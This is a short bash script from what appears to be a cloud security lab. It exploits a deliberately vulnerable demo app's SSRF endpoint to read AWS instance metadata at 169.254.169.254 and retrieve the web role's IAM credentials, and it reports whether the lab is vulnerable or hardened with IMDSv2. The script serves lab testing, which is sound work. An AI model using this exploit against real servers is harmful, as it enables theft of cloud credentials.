#!/usr/bin/env bash
# P2: SSRF + IMDSv1. Through the demo app, ask the server to fetch its own metadata service and hand
# back the web-role credentials. Needs the lab built with: make up ENV=vuln TFARGS="-var enable_ssrf_demo=true -var my_ip=$(curl -s ifconfig.me)/32"
. "$(dirname "$0")/lib.sh"; need_creds
ip="$(tf web_server | grep -o '"public_ip" = "[^"]*"' | cut -d'"' -f4)"
base="http://$ip:8080/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
info "asking the SSRF app for the instance role name"
role="$(curl -s --max-time 8 "$base" || true)"
[ -n "$role" ] || { echo "  (no response: SSRF demo not enabled, or hardened)"; exit 2; }
creds="$(curl -s --max-time 8 "${base}${role}")"
if echo "$creds" | grep -q SecretAccessKey; then
  pass "stole web-role credentials via SSRF+IMDSv1 (role: $role)"
else
  echo "  (IMDS refused the token-less request: IMDSv2 enforced, hardened)"; exit 2
fi
